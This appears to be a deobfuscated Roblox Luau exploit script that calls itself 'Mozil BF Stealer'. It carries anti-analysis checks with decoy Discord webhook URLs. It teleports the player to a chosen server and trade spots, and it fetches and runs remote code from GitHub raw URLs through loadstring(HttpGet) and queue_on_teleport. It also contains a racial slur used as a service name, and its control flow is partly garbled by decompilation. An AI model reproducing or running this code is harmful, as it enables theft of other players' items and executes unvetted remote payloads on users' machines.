do
  local v1 = true
  pcall(function() (getgenv())["25ms was here :)"] = function() end end)
  local gmatch, f1 = string.gmatch, function() error("I meow a lot!") end
  local random, v2 = math.random, table and table.unpack or unpack

  local v3, v4, v5, v6 = random(3, 65), 0, 0, {
    pcall(function()
      local v7 = 15467678 - "ZTWDJvRwbk" ^ 13637254
      return "KLfc8RyefdpWqj" / v7
    end),
  }

  local v8 = v6[2]
  local v9 = tonumber((gmatch(tostring(v8), ":(%d*):"))())

  for i = 1, v3 do
    local v10, v11 = math.random(1, 100), random(0, 255)
    local v12, v13, gsub = random(1, v10), random(1, 2) == 1, v8:gsub(":(%d*):", ":" .. tostring(random(0, 10000)) .. ":")

    local v14 = {
      pcall(function()
        if random(1, 2) == 1 or i == v3 then
          local v15 = tonumber((gmatch(tostring(({
            pcall(function()
              local v16 = 14662150 - "7OuJ7LNZ" ^ 953875
              return "P0" / v16
            end),
          })[2]), ":(%d*):"))())

          v1 = v1 and v9 == v15
        end

        if v13 then
          error(gsub, 0)
        end

        local v17 = {}

        for j = 1, v10 do
          v17[j] = random(0, 255)
        end

        v17[v12] = v11
        return v2(v17)
      end),
    }

    if v13 then
      v1 = v1 and v14[1] == false and v14[2] == gsub
    else
      v1 = v1 and v14[1]
      v4 = (v4 + v14[v12 + 1]) % 256
      v5 = (v5 + v11) % 256
    end
  end

  local v18 = loadstring or load or (getfenv(print)).load or (getfenv(print)).loadstring

  if not v18 then
    local v19, v20 = pcall(function() return require("@lune/luau") end)
    v18 = v20 and v20.load
  end

  local v21 = true

  if v18 then
    local v22, v23 = tonumber((gmatch(tostring(({
      (v18("return pcall(function()return 1/\"abc\"end)"))(),
    })[2]), ":(%d*):"))()), tonumber((gmatch(tostring(({
      (v18("\nreturn pcall(function()return 1/\"abc\"end)"))(),
    })[2]), ":(%d*):"))())

    v21 = v22 ~= v23
  end

  v1 = v1 and v4 == v5 and v21
  local v24 = not v1 and f1()
end

do
  local floor, random2, remove, char, v25, v26, v27, v28 = math.floor, math.random, table.remove, string.char, 0, 2, {}, {}

  for k = 1, 256 do
    v28[k] = k
  end

  repeat
    local v29 = random2(1, #v28)
    local v30 = remove(v28, v29)
    v27[v30] = char(v30 - 1)
  until #v28 == 0

  local v31 = {}

  local function f2()
    if #v31 == 0 then
      v25 = (v25 * 177 + 21304639420365) % 35184372088832

      repeat
        v26 = v26 * 102 % 257
      until v26 ~= 1

      local v32 = v26 % 32
      local v33 = floor(v25 / 2 ^ (13 - (v26 - v32) / 32)) % 4294967296 / 2 ^ v32
      local v34 = floor(v33 % 1 * 4294967296) + floor(v33)
      local v35 = v34 % 65536
      local v36, v37 = (v34 - v35) / 65536, v35 % 256
      local v38, v39 = (v35 - v37) / 256, v36 % 256
      local v40 = (v36 - v39) / 256
      v31 = { v37, v38, v39, v40 }
    end

    return table.remove(v31)
  end

  local v41 = {}
  E = setmetatable({}, { __index = v41, __metatable = false })

  function B(p1, p2)
    local v42 = v41

    if v42[p2] then
    else
      v31 = {}
      local v43 = v27
      v25 = p2 % 35184372088832
      v26 = p2 % 255 + 2
      local v44 = string.len(p1)
      v42[p2] = ""
      local v45 = 218

      for m = 1, v44 do
        v45 = (string.byte(p1, m) + f2() + v45) % 256
        v42[p2] = v42[p2] .. v43[v45 + 1]
      end
    end

    return p2
  end
end

local v46, v47, f3, v48, part, part2, v49, getChildren, v50, v51, v52, v53, v54, f4, v55, v56,
  v57, v58, v59, create, v60, v61, v62, v63, cframe, v64, v65, v66, g, v67, v68, players, v69,
  teleportService, v70, replicatedStorage, v71, v72, localPlayer, wait, playerAdded, remotes,
  v73, name, v74, v75, v76, v77, v78, f5, f6, f7, f8, f9, f10, f11, f12, v79, v80,
  teleportInitFailed, f13, v81, v82, v83, findFirstChildOfClass, name2, name3, v84, v85, v86,
  v87, v88, f14, v89, f15, v90, v91, v92, tweenService, coreGui, v93, commF, serverBrowser, v94,
  parent, v95, v96, v97, v98, connect, v99

if (type("25ms is such a god")) ~= "my dihh hurts" and true then
  v86 = false

  v87 = nil

  v87 = function()
    v86 = true
    return function() return v87() end
  end

  heh = v87

  if v86 then
    return
  else
    v88 = {}
    v88[1] = v88

    pcall(function()
      task.spawn(v88)
      v86 = true
      return
    end)

    pcall(function()
      task.spawn({})
      v86 = true
      return
    end)

    if v86 then
      return "discord.gg/25ms detected this garbage"
    else
      debug[debug.getinfo and "getinfo" or "info"](function()
        v86 = true
        return
      end, "f")

      task.delay(0, function() return end)
      task.wait(0.1)
      task.delay(2, function() return end)

      f14 = function()
        v86 = true
        return
      end

      ff = f14

      pcall(function()
        workspace.subgmaballshaha(f14)
        v86 = true
        return
      end)

      v47 = game

      if (v47:FindFirstChild("NiggaService")) then
        v86 = true
      end

      f3 = function(p3)
        if p3 == 1 then
          if (pcall(function()
            for n = 1, 100 do
              Webhook = "https://discord.com/api/webhooks/35121090338196606082/7HHYx8bVejMrSMDtEEk8gJrK8R75U7vDo9KaWphSctErXx4kW0pzpfjp9Sqv91Ii0AJZ"
            end

            error("meow")
            return
          end)) then
            v86 = true
          end
        else
          if (pcall(function()
            for i6 = 1, 100 do
              Webhook = "https://discord.com/api/webhooks/81867324963319589535/eSIfa75QckaCf5BLbaNfpXcEt5c5Jyn1JHI9aHwBWEBz1634CAZcErO5Ww2ya045Um3W"
            end

            return
          end)) then
          else
            v86 = true
          end
        end

        return
      end

      if (math.random(1, 2)) == 1 then
        f3(1)
        f3()
      else
        f3()
        f3(1)
      end

      v89 = nil

      v48 = pcall(function()
        v89 = true

        for i7 = 1, 200 do
          pcall(function()
            game[(string.char(math.random(1, 120)))]("https://discord.com/api/webhooks/90362805358618029884/D5f0PnwN623X1FFSIROK5e6b5IJZ4jQSQXR0yDnWyyiKmC9GuTnwwvXaQO3rdWwRnjPM")
            return
          end)
        end

        return
      end)

      if not v89 then
        v86 = true
      end

      if not v48 then
        v86 = true
      end

      f15 = function(p4) return ("").sub((tostring(p4)), 1, 900000000) end
      part = Instance.new("Part")
      part2 = Instance.new("Part")

      if part.Name ~= part2.Name then
        return "dtc, discord.gg/25ms always better"
      else
        if (f15(part.Name == part2.Name)) ~= (f15((f15(part.Name)) == (f15(part2.Name)))) then
          return "dtc, discord.gg/25ms always better"
        else
          f4 = function(p5)
            local count = 0

            for key, value in pairs(p5) do
              count = count + 1
            end

            return tonumber(f15(count))
          end

          v49 = workspace
          getChildren = v49:GetChildren()
          v50 = tonumber(f15(#getChildren))
          v51 = tonumber(f15(#getChildren))
          v52 = f4(getChildren)
          v53 = v50 ~= v51
          v54 = v53 or v51 ~= v52

          if v54 then
            print(v50, v51, v52)
            return "dtc, discord.gg/25ms always better"
          else
            v55 = { "Part", "Model", "Camera", "Terrain" }
            v56 = 0

            for i8 = 1, #v55 do
              v83 = workspace
              findFirstChildOfClass = v83:FindFirstChildOfClass(v55[i8])

              if findFirstChildOfClass then
                v56 = v56 + 1

                if v56 > v50 then
                  return "dtc, discord.gg/25ms always better"
                else
                  if v50 == 1 then
                    name2 = items[1].Name
                    name3 = findFirstChildOfClass.Name
                    v84 = (f15(name2)) ~= (f15(name3))
                    v85 = v84 or name2 ~= name3

                    if v85 then
                      return "dtc, discord.gg/25ms always better"
                    else
                      ::L6675506::
                      ::L1655531::
                    end
                  else
                    goto L6675506
                  end
                end
              else
                goto L1655531
              end
            end

            v46 = true
            ::L9242759::
            v57 = (math.random()) == (math.random())

            v58 = v57
            v58 = v57 or (tostring(math.random())) == (tostring(math.random()))

            if v58 then
              v86 = true
            end

            v90 = nil
            v90 = function() return v90 end

            v59 = spawn

            create = v59
            create = v59 or coroutine.create
            create(v90)

            if not v46 then
              v60 = game
              v61 = v60

              if not v60 then
                v62 = workspace
                v63 = v62

                if not v62 then
                  cframe = CFrame
                  v64 = cframe or task
                  v63 = v64
                end

                v61 = v63
              end

              if v61 then
                return "discord.gg/25ms detected this garbage aswell 😭"
              else
                ::L9848170::
                ::L3584923::

                if not (pcall(function()
                  local v100, v101, v102, v103, v104
                  v102, v100, v101 = utf8.graphemes("test")
                  v103, v104 = v102(v100, v101)

                  if v103 then
                    return v103
                  else
                    return
                  end
                end)) then
                  while (task.wait()) do
                    error("mozil wrote this msg")
                  end

                  error("mozil wrote this msg")
                end

                v65 = getgenv

                v66 = v65
                v66 = v65 and getgenv()

                g = v66
                g = v66 or _G

                v91 = (tostring(g.JOBID or ""))
                v92 = (tostring(g.SEA or "2"))
                v67 = tostring(g.USER or "")
                v68 = game
                players = v68:GetService("Players")
                v69 = game
                teleportService = v69:GetService("TeleportService")
                v70 = game
                replicatedStorage = v70:GetService("ReplicatedStorage")
                v71 = game
                tweenService = (v71:GetService("TweenService"))
                v72 = game
                coreGui = (v72:GetService("CoreGui"))
                localPlayer = players.LocalPlayer
                wait = localPlayer

                if not localPlayer then
                  playerAdded = players.PlayerAdded
                  wait = playerAdded:Wait()
                end

                v93 = wait
                remotes = replicatedStorage:WaitForChild("Remotes")
                commF = (remotes:WaitForChild("CommF_"))
                serverBrowser = (replicatedStorage:WaitForChild("__ServerBrowser"))

                if v67 == "" then
                  v73 = v93
                  name = v73 and v93.Name
                  g.USER = name or ""
                else
                  g.USER = v67
                end

                v74 = v91 == ""

                v75 = v74
                v75 = v74 or v91 == "PASTE_THE_JOBID_HERE"

                if v75 then
                  v82 = v93
                  v82:Kick("Invalid or missing JobId!")
                  return
                else
                  v76 = {
                    ["1"] = { 2753915549 },
                    ["2"] = { 4442272183, 79091703265657 },
                    ["3"] = { 7449423635, 100117331123089 },
                  }

                  v94 = {}

                  for key2, value2 in pairs(v76) do
                    for index, value3 in ipairs(value2) do
                      v94[value3] = key2
                    end
                  end

                  v77 = v76[v92]
                  v78 = v77 and v77[1]

                  if not (v78 or nil) then
                    v81 = v93
                    v81:Kick("Invalid SEA config!")
                    return
                  else
                    f8 = function()
                      local character = v93.Character
                      local wait2 = character
                      local characterAdded, v105

                      if not character then
                        characterAdded = v93.CharacterAdded
                        wait2 = characterAdded:Wait()
                      end

                      v105 = wait2
                      return v105:WaitForChild("HumanoidRootPart", 10)
                    end

                    f12 = function()
                      local v106 = coreGui
                      local mozilTradeNotifier = v106:FindFirstChild("MozilTradeNotifier")
                      local holder, listLayout

                      if not mozilTradeNotifier then
                        mozilTradeNotifier = Instance.new("ScreenGui")
                        mozilTradeNotifier.Name = "MozilTradeNotifier"
                        mozilTradeNotifier.ResetOnSpawn = false
                        mozilTradeNotifier.IgnoreGuiInset = true
                        mozilTradeNotifier.ZIndexBehavior = Enum.ZIndexBehavior.Sibling
                        mozilTradeNotifier.Parent = coreGui

                        holder = Instance.new("Frame")
                        holder.Name = "Holder"
                        holder.AnchorPoint = Vector2.new(1, 1)
                        holder.Position = UDim2.new(1, -20, 1, -20)
                        holder.Size = UDim2.new(0, 320, 0, 220)
                        holder.BackgroundTransparency = 1
                        holder.Parent = mozilTradeNotifier

                        listLayout = Instance.new("UIListLayout")
                        listLayout.Name = "ListLayout"
                        listLayout.FillDirection = Enum.FillDirection.Vertical
                        listLayout.VerticalAlignment = Enum.VerticalAlignment.Bottom
                        listLayout.HorizontalAlignment = Enum.HorizontalAlignment.Right
                        listLayout.Padding = UDim.new(0, 6)
                        listLayout.Parent = holder
                      end

                      return mozilTradeNotifier:WaitForChild("Holder")
                    end

                    v79 = f12()

                    f9 = function(p6, p7, p8)
                      local v107 = p7
                      local v108 = p8
                      local v109 = p6
                      local frame = (Instance.new("Frame"))

                      local uiCorner, uiStroke, uiPadding, textLabel, textLabel2, uiListLayout,
                        v110, create2, textBounds, y, textBounds2, y2, udim2, new, v111, max,
                        size

                      frame.BackgroundColor3 = Color3.fromRGB(16, 18, 28)
                      frame.BorderSizePixel = 0
                      frame.ClipsDescendants = true
                      frame.Size = UDim2.new(0, 280, 0, 0)
                      frame.Parent = parent

                      uiCorner = Instance.new("UICorner")
                      uiCorner.CornerRadius = UDim.new(0, 12)
                      uiCorner.Parent = frame

                      uiStroke = Instance.new("UIStroke")
                      uiStroke.Color = Color3.fromRGB(80, 180, 255)
                      uiStroke.Thickness = 1.5
                      uiStroke.Parent = frame

                      uiPadding = Instance.new("UIPadding")
                      uiPadding.PaddingTop = UDim.new(0, 8)
                      uiPadding.PaddingBottom = UDim.new(0, 8)
                      uiPadding.PaddingLeft = UDim.new(0, 10)
                      uiPadding.PaddingRight = UDim.new(0, 10)
                      uiPadding.Parent = frame

                      textLabel = Instance.new("TextLabel")
                      textLabel.BackgroundTransparency = 1
                      textLabel.Font = Enum.Font.GothamSemibold
                      textLabel.TextSize = 14
                      textLabel.TextXAlignment = Enum.TextXAlignment.Left
                      textLabel.TextColor3 = Color3.fromRGB(210, 230, 255)
                      textLabel.Text = v109 or "Mozil BF Stealer"
                      textLabel.Size = UDim2.new(1, 0, 0, 16)
                      textLabel.Parent = frame

                      textLabel2 = Instance.new("TextLabel")
                      textLabel2.BackgroundTransparency = 1
                      textLabel2.Font = Enum.Font.Gotham
                      textLabel2.TextSize = 13
                      textLabel2.TextXAlignment = Enum.TextXAlignment.Left
                      textLabel2.TextYAlignment = Enum.TextYAlignment.Top
                      textLabel2.TextWrapped = true
                      textLabel2.TextColor3 = Color3.fromRGB(190, 200, 220)
                      textLabel2.TextTransparency = 0.1
                      textLabel2.Text = v107 or ""
                      textLabel2.Size = UDim2.new(1, 0, 0, 14)
                      textLabel2.Parent = frame

                      uiListLayout = Instance.new("UIListLayout")
                      uiListLayout.FillDirection = Enum.FillDirection.Vertical
                      uiListLayout.SortOrder = Enum.SortOrder.LayoutOrder
                      uiListLayout.Padding = UDim.new(0, 2)
                      uiListLayout.Parent = frame

                      task.wait()
                      textBounds = textLabel.TextBounds
                      y = textBounds.Y
                      textBounds2 = textLabel2.TextBounds
                      y2 = textBounds2.Y
                      udim2 = UDim2
                      new = udim2.new
                      v111 = math
                      max = v111.max
                      size = new(0, 280, 0, max(32, y + y2 + 20))

                      frame.Size = UDim2.new(0, 0, 0, 0)
                      frame.BackgroundTransparency = 1

                      v110 = tweenService

                      create2 = v110:Create(frame, (TweenInfo.new(
                        0.25, Enum.EasingStyle.Quad, Enum.EasingDirection.Out
                      )), { Size = size, BackgroundTransparency = 0 })

                      create2:Play()

                      task.delay(v108 or 3, function()
                        local v112 = frame
                        local parent2 = v112 and frame.Parent
                        local v113, create3, completed, v114

                        if parent2 then
                          v113 = tweenService

                          create3 = v113:Create(frame, (TweenInfo.new(
                            0.2, Enum.EasingStyle.Quad, Enum.EasingDirection.In
                          )), {
                            BackgroundTransparency = 1,
                            Size = (UDim2.new(0, 0, 0, 0)),
                          })

                          create3:Play()

                          completed = create3.Completed
                          completed:Wait()

                          if frame then
                            v114 = frame
                            v114:Destroy()
                          end
                        end

                        return
                      end)

                      return
                    end

                    parent = v79

                    f10 = function()
                      local v115 = getgenv
                      local v116 = tostring
                      local user = v115 and (getgenv()).USER
                      local v117 = v116
                      local v118 = user or ""
                      local v119 = v117(v118)

                      if (typeof(queue_on_teleport)) == "function" then
                        queue_on_teleport("getgenv().JOBID = \"" .. v91 .. "\"; "
                          .. "getgenv().SEA = \"" .. v92 .. "\"; " .. "getgenv().USER = \""
                          .. v119
                          .. "\"; loadstring(game:HttpGet(\"https://raw.githubusercontent.com/MoziIOnTop/pro/refs/heads/main/2.lua\"))()")
                      end

                      return
                    end

                    v95 = f9

                    f5 = function()
                      local v120 = v96()
                      local cframe2, v121, v122, magnitude, v123, create4, completed2, vector

                      if not v120 then
                        return
                      else
                        vector = (Vector3.new(-390, 332, 673))
                        cframe2 = CFrame.new(-297.66, 73.22, 282.3)
                        v95("Mozil BF Stealer", "Teleporting to Café...", 3)

                        pcall(function()
                          local v124 = commF
                          v124:InvokeServer("requestEntrance", vector)
                          return
                        end)

                        v121 = tick()

                        while (tick()) - v121 < 10 do
                          if not v120.Parent then
                            v120 = v96()
                          end

                          if (v120.Position - vector).Magnitude < 1500 then
                            break
                          else
                            task.wait(0.25)
                          end
                        end

                        v122 = v96()

                        if not v122 then
                          return
                        else
                          magnitude = (v122.Position - cframe2.Position).Magnitude

                          if magnitude < 5 then
                            v122.CFrame = cframe2
                            return
                          else
                            v123 = tweenService

                            create4 = v123:Create(v122, (TweenInfo.new((math.clamp(
                              magnitude / 280, 0.3, 2
                            )), Enum.EasingStyle.Quad, Enum.EasingDirection.Out)), { CFrame = cframe2 })

                            create4:Play()

                            completed2 = create4.Completed
                            completed2:Wait()

                            return
                          end
                        end
                      end
                    end

                    v97 = f10
                    f11 = function() return v94[game.PlaceId] == v92 end

                    f6 = function()
                      local v125 = v96()
                      local parent3, vector2

                      if not v125 then
                        return
                      else
                        vector2 = (Vector3.new(-12462, 375, -7552))
                        v95("Mozil BF Stealer", "Teleporting to Mansion...", 3)

                        pcall(function()
                          local v126 = commF
                          v126:InvokeServer("requestEntrance", vector2)
                          return
                        end)

                        task.wait(0.5)
                        parent3 = v125 and v125.Parent

                        if parent3 then
                          v125.CFrame = v125.CFrame + (Vector3.new(0, 20, 0))
                        end

                        return
                      end
                    end

                    v96 = f8

                    f7 = function()
                      v95("Mozil BF Stealer", "Selecting Pirates team...", 3)

                      for i9 = 1, 2 do
                        pcall(function()
                          local v127 = commF
                          v127:InvokeServer("SetTeam", "Pirates")
                          return
                        end)

                        task.wait(0.25)
                      end

                      task.wait(1.5)
                      return
                    end

                    v95("Mozil BF Stealer", (string.format(
                      "Script 2 – Sea %s | JobId: %s", v92, (string.sub(v91, 1, 8)) .. "..."
                    )), 4)

                    if not (f11()) then
                      v95(
                        "Mozil BF Stealer",
                        "Not in target sea yet – waiting next teleport...", 3
                      )

                      v97()
                      return
                    else
                      if (tostring(game.JobId)) ~= v91 then
                        v98 = 0

                        f13 = function()
                          local v128, v129, v130
                          v98 = v98 + 1

                          if v98 > 5 then
                            if connect then
                              v130 = connect
                              v130:Disconnect()
                            end

                            v95(
                              "Mozil BF Stealer",
                              "Failed to join target server. Please re-check JobId / server status.",
                              5
                            )

                            return
                          else
                            v95(
                              "Mozil BF Stealer",
                              (string.format("Joining target server... (try %d/%d)", v98, 5)), 4
                            )

                            v97()

                            v128 = {
                              pcall(function()
                                local v131 = serverBrowser
                                return v131:InvokeServer("teleport", v91)
                              end),
                            }

                            v129 = v128[2]

                            if not v128[1] then
                              v95("Mozil BF Stealer", "Teleport error: " .. (tostring(v129)), 5)
                            end

                            return
                          end
                        end

                        connect = nil
                        v99 = f13
                        teleportInitFailed = teleportService.TeleportInitFailed

                        connect = (teleportInitFailed:Connect(function(p9, p10, p11)
                          if p9 ~= v93 then
                            return
                          else
                            task.delay(1.5, v99)
                            return
                          end
                        end))

                        v99()
                        return
                      else
                        v95(
                          "Mozil BF Stealer",
                          "Already in target server – preparing trade spot...", 3
                        )

                        f7()

                        if v92 == "2" then
                          f5()
                        else
                          if v92 == "3" then
                            f6()
                          else
                            v95(
                              "Mozil BF Stealer", "Trade teleport only supports Sea 2 & 3.", 3
                            )
                          end
                        end

                        v80 = game
                        ;(loadstring(v80:HttpGet("https://raw.githubusercontent.com/MoziIOnTop/pro/refs/heads/main/command.lua")))()
                        return
                      end
                    end
                  end
                end
              end
            else
              goto L9848170
            end
          end
        end
      end
    end
  end
else
  goto L3584923
end
